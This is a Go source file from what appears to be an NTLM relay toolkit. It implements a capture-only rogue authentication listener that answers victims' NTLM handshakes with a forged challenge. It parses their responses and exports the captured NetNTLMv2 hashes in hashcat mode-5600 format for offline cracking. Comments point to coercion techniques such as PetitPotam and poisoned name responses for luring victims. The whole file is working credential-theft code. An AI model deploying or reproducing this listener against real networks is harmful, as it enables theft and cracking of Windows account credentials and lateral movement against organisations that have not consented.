package relay

import (
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"strings"
	"sync"
	"time"
	"unicode/utf16"
)

// Capture-only mode: a rogue authentication listener that COLLECTS NetNTLMv2
// challenge/response pairs for offline cracking and relays NOTHING.
//
// WHY THIS IS A SEPARATE THING FROM THE RELAY. A relay is only useful when the
// victim's NTLM response can be forwarded, live, into a third connection whose
// server accepts it (no EPA / no SMB signing / no channel binding). When those
// mitigations are enforced — the modern default on a hardened estate — the relay
// dies, but the captured response does not become worthless: NetNTLMv2 is still
// crackable offline, and a machine account's response often yields its password
// (the same pivot PetitPotam-to-relay gives you, just slower and quieter). The
// capture listener is also the "no target yet" case: an operator standing up a
// coercion listener before a relay target is chosen.
//
// WHAT IT DOES. It terminates the NTLM handshake exactly like the relay front-end
// (HTTP or SMB2, see http_capture.go / smb2_capture.go) by supplying a LOCAL
// Challenge message, then parses the victim's AUTHENTICATE message and records
// {user, domain, server-challenge, NTProofStr, blob} — the five fields hashcat
// mode 5600 needs. It holds NO target connection and sends the response nowhere.
//
// WHAT IT IS NOT. There is no coercion here either (that is operator-supplied:
// PetitPotam/PrinterBug/DFSCoerce, or a poisoned name response). It does not
// crack. It does not relay. The captured material is a credential artifact and
// is treated as one: it is never logged, only returned on an explicit export.
//
// VERIFIABLE CORE (pure-Go, unit-tested against an in-process victim through the
// real HTTP/SMB2 front-ends). The listener must FIRST be told to capture, and
// only then comes the coercion.

// NetNTLMv2 is one captured NTLMv2 challenge/response. It carries the five fields
// hashcat mode 5600 consumes, plus provenance for the operator's ledger.
type NetNTLMv2 struct {
	User        string
	Domain      string
	Workstation string

	Challenge  [8]byte // the server challenge we sent (Type-2, offset 24)
	NTProofStr []byte  // 16 bytes: NtChallengeResponse[:16]
	Blob       []byte  // NtChallengeResponse[16:] — the client's blob/AV pairs

	Source     string    // "http" | "smb" — which front-end captured it
	Victim     string    // remote address of the authenticating client
	CapturedAt time.Time // when the front-end observed the AUTHENTICATE
}

// HashcatLine renders the hashcat mode-5600 (NetNTLMv2) hash string:
//
//	USER::DOMAIN:SERVERCHALLENGE:NTPROOFSTR:BLOB   (hex, uppercased)
//
// The challenge is the 8 bytes we issued; NTProofStr + blob together are the
// client's NtChallengeResponse. This is the exact format `hashcat -m 5600` and
// John's `netntlmv2` both accept.
func (h NetNTLMv2) HashcatLine() string {
	return fmt.Sprintf("%s::%s:%s:%s:%s",
		h.User, h.Domain,
		strings.ToUpper(hex.EncodeToString(h.Challenge[:])),
		strings.ToUpper(hex.EncodeToString(h.NTProofStr)),
		strings.ToUpper(hex.EncodeToString(h.Blob)))
}

// Ledger is a thread-safe, de-duplicated collection of captured NetNTLMv2
// responses. Deduplication is by the full hash string, so a victim that retries
// the same handshake does not inflate the count — but two different handshakes
// (different client challenge/timestamp) both survive, which is what an operator
// wants when a single crack attempt fails.
type Ledger struct {
	mu     sync.Mutex
	hashes []NetNTLMv2
	seen   map[string]bool
}

// NewLedger creates an empty ledger.
func NewLedger() *Ledger {
	return &Ledger{seen: map[string]bool{}}
}

// Add records a capture. It returns true when the hash was new (and false for a
// duplicate), so a caller can log only fresh material.
func (l *Ledger) Add(h NetNTLMv2) bool {
	key := h.HashcatLine()
	l.mu.Lock()
	defer l.mu.Unlock()
	if l.seen[key] {
		return false
	}
	l.seen[key] = true
	l.hashes = append(l.hashes, h)
	return true
}

// Count returns the number of distinct captures held.
func (l *Ledger) Count() int {
	l.mu.Lock()
	defer l.mu.Unlock()
	return len(l.hashes)
}

// List returns a copy of the captured material (secrets included — callers are
// responsible for not logging it).
func (l *Ledger) List() []NetNTLMv2 {
	l.mu.Lock()
	defer l.mu.Unlock()
	out := make([]NetNTLMv2, len(l.hashes))
	copy(out, l.hashes)
	return out
}

// Export renders the ledger as a newline-terminated hashcat 5600 word list, ready
// to feed `hashcat -m 5600 hashes.txt wordlist.txt`. Empty when nothing is held.
func (l *Ledger) Export() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	if len(l.hashes) == 0 {
		return ""
	}
	var b strings.Builder
	for _, h := range l.hashes {
		b.WriteString(h.HashcatLine())
		b.WriteByte('\n')
	}
	return b.String()
}

// captureHashcatHeader is prepended to exports as a comment so an operator who
// finds the file later knows exactly how to use it.
const captureHashcatHeader = "# NetNTLMv2 captures — crack with: hashcat -m 5600 <file> <wordlist>\n"

// ExportDocumented is Export with a leading comment line. Hashcat ignores lines
// beginning with '#'.
func (l *Ledger) ExportDocumented() string {
	body := l.Export()
	if body == "" {
		return ""
	}
	return captureHashcatHeader + body
}

// victimAware is implemented by capture targets that want the peer address the
// front-end knows but the TargetFactory does not. The relay targets do not
// implement it; only the capture-only sinkhole does.
type victimAware interface{ setVictim(string) }

// SessionSink receives a completed NTLM handshake from a front-end. *Manager is
// the relay sink (stores hijackable sessions); discardSink is the capture-only
// sink (the SinkholeTarget already recorded the hash, nothing to store).
type SessionSink interface {
	Add(*RelaySession) (string, error)
}

// discardSink is the capture-only SessionSink: it accepts a completed handshake
// without retaining it. The interesting data was recorded by the SinkholeTarget
// during Authenticate.
type discardSink struct{}

func (discardSink) Add(*RelaySession) (string, error) { return "capture-only", nil }

// NewDiscardSink returns the capture-only SessionSink. A front-end is wired to
// this instead of a *Manager when there is no relay target: the interesting data
// (the NetNTLMv2) was already recorded by the SinkholeTarget during Authenticate,
// so there is no hijackable session to keep.
func NewDiscardSink() SessionSink { return discardSink{} }

// SinkholeTarget is a Target that terminates the NTLM handshake locally: it
// answers the victim's NEGOTIATE with its own CHALLENGE and, on AUTHENTICATE,
// records the NetNTLMv2 into the ledger. It opens no outbound connection.
type SinkholeTarget struct {
	ledger    *Ledger
	source    string
	challenge [8]byte
	target    string // TargetName advertised in the CHALLENGE
	domain    string
	computer  string
	log       Logf

	mu     sync.Mutex
	victim string
}

// defaultSinkhole{Target,Domain,Computer} are the names a capture-only front-end
// advertises when the operator has not supplied a more specific identity. They
// appear in the challenge's TargetInfo, which the client copies verbatim into its
// response blob, so a wild guess is cosmetically visible but never breaks the
// capture. An operator who cares about blending can set them.
const (
	defaultSinkholeTarget   = "WORKGROUP"
	defaultSinkholeDomain   = "WORKGROUP"
	defaultSinkholeComputer = "WIN-RD"
)

// SinkholeFactory returns a TargetFactory that mints a fresh SinkholeTarget (with
// a fresh CSPRNG challenge) per victim connection and records into ledger.
func SinkholeFactory(ledger *Ledger, source string, log Logf) TargetFactory {
	if log == nil {
		log = func(string, ...any) {}
	}
	return func() (Target, error) {
		var c [8]byte
		if _, err := rand.Read(c[:]); err != nil {
			return nil, fmt.Errorf("relay: capture-only challenge: %w", err)
		}
		return &SinkholeTarget{
			ledger:    ledger,
			source:    source,
			challenge: c,
			target:    defaultSinkholeTarget,
			domain:    defaultSinkholeDomain,
			computer:  defaultSinkholeComputer,
			log:       log,
		}, nil
	}
}

func (t *SinkholeTarget) setVictim(v string) {
	t.mu.Lock()
	t.victim = v
	t.mu.Unlock()
}

// Negotiate answers the victim's NEGOTIATE with a locally-built CHALLENGE. The
// victim's Type-1 is inspected only to confirm it is one; nothing about it is
// retained.
func (t *SinkholeTarget) Negotiate(type1 []byte) ([]byte, error) {
	if err := classifyExpect(type1, MsgNegotiate); err != nil {
		return nil, err
	}
	return BuildChallenge(t.challenge, t.target, t.domain, t.computer, time.Now()), nil
}

// Authenticate parses the victim's AUTHENTICATE and records the NetNTLMv2. A
// parse failure is returned (and the front-end answers 401), so a non-v2 or
// malformed response is never silently counted.
func (t *SinkholeTarget) Authenticate(type3 []byte) error {
	auth, err := ParseAuthenticate(type3)
	if err != nil {
		return err
	}
	t.mu.Lock()
	victim := t.victim
	t.mu.Unlock()

	h := NetNTLMv2{
		User:        auth.User,
		Domain:      auth.Domain,
		Workstation: auth.Workstation,
		Challenge:   t.challenge,
		NTProofStr:  auth.NTProofStr,
		Blob:        auth.Blob,
		Source:      t.source,
		Victim:      victim,
		CapturedAt:  time.Now(),
	}
	if t.ledger != nil && t.ledger.Add(h) {
		t.log("relay(capture-only): captured NetNTLMv2 for %s\\%s from %s", auth.Domain, auth.User, victim)
	}
	return nil
}

// Hijacker is never available in capture-only mode: there is no authenticated
// target leg to hijack. Returning an error (not nil) keeps a mis-wired `socks`
// start from silently proxying nothing.
func (t *SinkholeTarget) Hijacker() (Hijacker, error) {
	return nil, fmt.Errorf("relay: capture-only sinkhole has no hijackable leg (it never relays)")
}

// Close is a no-op: no resources are held.
func (t *SinkholeTarget) Close() error { return nil }

// AuthenticateFields is the parsed subset of an AUTHENTICATE_MESSAGE that the
// NetNTLMv2 ledger needs.
type AuthenticateFields struct {
	User        string
	Domain      string
	Workstation string
	NTProofStr  []byte // 16 bytes
	Blob        []byte // remainder of the NtChallengeResponse
}

// NTLM AUTHENTICATE (Type-3) field offsets (MS-NLMP 2.2.1.3).
const (
	ntlmType3MinLen = 64
	offDomainName   = 28
	offUserName     = 36
	offWorkstation  = 44
	offNtResponse   = 20
	offNegotiateFlg = 60
)

// ParseAuthenticate decodes an AUTHENTICATE_MESSAGE into the fields the ledger
// needs. It bounds-checks every descriptor and rejects a response that is too
// short to carry a 16-byte NTProofStr, so a malformed token is a clean error.
func ParseAuthenticate(type3 []byte) (*AuthenticateFields, error) {
	if len(type3) < ntlmType3MinLen {
		return nil, fmt.Errorf("relay: authenticate too short (%d bytes, need >= %d)", len(type3), ntlmType3MinLen)
	}
	if mt, err := MessageType(type3); err != nil {
		return nil, err
	} else if mt != MsgAuthenticate {
		return nil, fmt.Errorf("relay: expected NTLM AUTHENTICATE (type 3), got type %d", mt)
	}

	flags := binary.LittleEndian.Uint32(type3[offNegotiateFlg : offNegotiateFlg+4])
	unicode := flags&ntlmFlagUnicode != 0

	user, err := ntlmStringField(type3, offUserName, unicode)
	if err != nil {
		return nil, fmt.Errorf("relay: authenticate user: %w", err)
	}
	domain, err := ntlmStringField(type3, offDomainName, unicode)
	if err != nil {
		return nil, fmt.Errorf("relay: authenticate domain: %w", err)
	}
	ws, err := ntlmStringField(type3, offWorkstation, unicode)
	if err != nil {
		return nil, fmt.Errorf("relay: authenticate workstation: %w", err)
	}

	ntResp, err := ntlmField(type3, offNtResponse)
	if err != nil {
		return nil, fmt.Errorf("relay: authenticate nt-response: %w", err)
	}
	if len(ntResp) < 16 {
		return nil, fmt.Errorf("relay: NtChallengeResponse too short (%d bytes) — not NTLMv2?", len(ntResp))
	}
	return &AuthenticateFields{
		User:        user,
		Domain:      domain,
		Workstation: ws,
		NTProofStr:  append([]byte(nil), ntResp[:16]...),
		Blob:        append([]byte(nil), ntResp[16:]...),
	}, nil
}

// ntlmField reads a (len, maxlen, offset) descriptor at off and returns the
// slice it points at, bounds-checked against the whole message.
func ntlmField(b []byte, off int) ([]byte, error) {
	if off+8 > len(b) {
		return nil, fmt.Errorf("descriptor at %d out of range", off)
	}
	n := int(binary.LittleEndian.Uint16(b[off : off+2]))
	start := int(binary.LittleEndian.Uint32(b[off+4 : off+8]))
	if n == 0 {
		return nil, nil
	}
	if start < 0 || start+n > len(b) {
		return nil, fmt.Errorf("payload [%d,%d) out of range (len %d)", start, start+n, len(b))
	}
	return b[start : start+n], nil
}

// ntlmStringField reads a string field and decodes it per the negotiated flags
// (UTF-16LE when Unicode was agreed — the normal case).
func ntlmStringField(b []byte, off int, unicode bool) (string, error) {
	raw, err := ntlmField(b, off)
	if err != nil {
		return "", err
	}
	if !unicode {
		return string(raw), nil
	}
	return decodeUTF16LE(raw), nil
}

// decodeUTF16LE decodes UTF-16LE, tolerating a stray odd trailing byte.
func decodeUTF16LE(b []byte) string {
	u := make([]uint16, 0, len(b)/2)
	for i := 0; i+1 < len(b); i += 2 {
		u = append(u, binary.LittleEndian.Uint16(b[i:]))
	}
	return string(utf16.Decode(u))
}

// encodeUTF16LE encodes s as UTF-16LE without a BOM.
func encodeUTF16LE(s string) []byte {
	if s == "" {
		return nil
	}
	u := utf16.Encode([]rune(s))
	out := make([]byte, 2*len(u))
	for i, r := range u {
		binary.LittleEndian.PutUint16(out[2*i:], r)
	}
	return out
}

// NTLM negotiate flags used when building a CHALLENGE (MS-NLMP 2.2.2.5). We
// advertise only what a capture needs: Unicode + NTLMv2 + target info.
const (
	ntlmFlagUnicode       uint32 = 0x00000001
	ntlmFlagRequestTarget uint32 = 0x00000002
	ntlmFlagNTLM          uint32 = 0x00000200
	ntlmFlagAlwaysSign    uint32 = 0x00008000
	ntlmFlagExtSessionSec uint32 = 0x00080000
	ntlmFlagTargetInfo    uint32 = 0x00800000
	ntlmFlag128           uint32 = 0x20000000
	ntlmFlag56            uint32 = 0x80000000
)

// AV_PAIR identifiers for the challenge's TargetInfo (MS-NLMP 2.2.2.1).
const (
	avNbComputerName  uint16 = 0x0001
	avNbDomainName    uint16 = 0x0002
	avDNSComputerName uint16 = 0x0003
	avDNSDomainName   uint16 = 0x0004
	avDNSTreeName     uint16 = 0x0005
	avTimestamp       uint16 = 0x0007
	avEOL             uint16 = 0x0000
)

// BuildChallenge assembles a CHALLENGE_MESSAGE (Type-2) from scratch. This is the
// piece that lets a capture-only listener exist without a real server: it is a
// complete, well-formed challenge carrying the operator's chosen challenge bytes
// and a TargetInfo block (names + timestamp) that Windows clients copy verbatim
// into the NTLMv2 blob.
//
// It intentionally does NOT set NEGOTIATE_VERSION, so the optional Version field
// is omitted and the header stays 48 bytes.
func BuildChallenge(challenge [8]byte, targetName, domain, computer string, now time.Time) []byte {
	nameBytes := encodeUTF16LE(targetName)
	targetInfo := buildTargetInfo(domain, computer, now)

	const hdr = 48
	msg := make([]byte, hdr)

	copy(msg, ntlmSignature)
	binary.LittleEndian.PutUint32(msg[8:12], MsgChallenge)

	// TargetNameFields (12), NegotiateFlags (20), ServerChallenge (24),
	// Reserved (32), TargetInfoFields (40).
	nameOff := hdr
	tinfoOff := hdr + len(nameBytes)
	binary.LittleEndian.PutUint16(msg[12:14], uint16(len(nameBytes)))
	binary.LittleEndian.PutUint16(msg[14:16], uint16(len(nameBytes)))
	binary.LittleEndian.PutUint32(msg[16:20], uint32(nameOff))

	flags := ntlmFlagUnicode | ntlmFlagRequestTarget | ntlmFlagNTLM | ntlmFlagAlwaysSign |
		ntlmFlagExtSessionSec | ntlmFlagTargetInfo | ntlmFlag128 | ntlmFlag56
	binary.LittleEndian.PutUint32(msg[20:24], flags)

	copy(msg[24:32], challenge[:])

	binary.LittleEndian.PutUint16(msg[40:42], uint16(len(targetInfo)))
	binary.LittleEndian.PutUint16(msg[42:44], uint16(len(targetInfo)))
	binary.LittleEndian.PutUint32(msg[44:48], uint32(tinfoOff))

	msg = append(msg, nameBytes...)
	msg = append(msg, targetInfo...)
	return msg
}

// buildTargetInfo builds the AV_PAIR list a v2-capable challenge should carry.
func buildTargetInfo(domain, computer string, now time.Time) []byte {
	var b []byte
	if domain != "" {
		b = appendAVPair(b, avNbDomainName, encodeUTF16LE(domain))
	}
	if computer != "" {
		b = appendAVPair(b, avNbComputerName, encodeUTF16LE(computer))
	}
	if computer != "" {
		b = appendAVPair(b, avDNSComputerName, encodeUTF16LE(computer))
	}
	if domain != "" {
		b = appendAVPair(b, avDNSDomainName, encodeUTF16LE(domain))
		b = appendAVPair(b, avDNSTreeName, encodeUTF16LE(domain))
	}
	b = appendAVPair(b, avTimestamp, filetime(now))
	b = appendAVPair(b, avEOL, nil)
	return b
}

// appendAVPair appends one AV_PAIR (AvId, AvLen, Value).
func appendAVPair(dst []byte, id uint16, value []byte) []byte {
	var hdr [4]byte
	binary.LittleEndian.PutUint16(hdr[0:2], id)
	binary.LittleEndian.PutUint16(hdr[2:4], uint16(len(value)))
	dst = append(dst, hdr[:]...)
	return append(dst, value...)
}

// filetime encodes t as a Windows FILETIME (100ns ticks since 1601-01-01).
func filetime(t time.Time) []byte {
	var ticks uint64
	if !t.IsZero() {
		const epochDelta = 116444736000000000
		ticks = uint64(t.UTC().UnixNano()/100) + epochDelta
	}
	var b [8]byte
	binary.LittleEndian.PutUint64(b[:], ticks)
	return b[:]
}
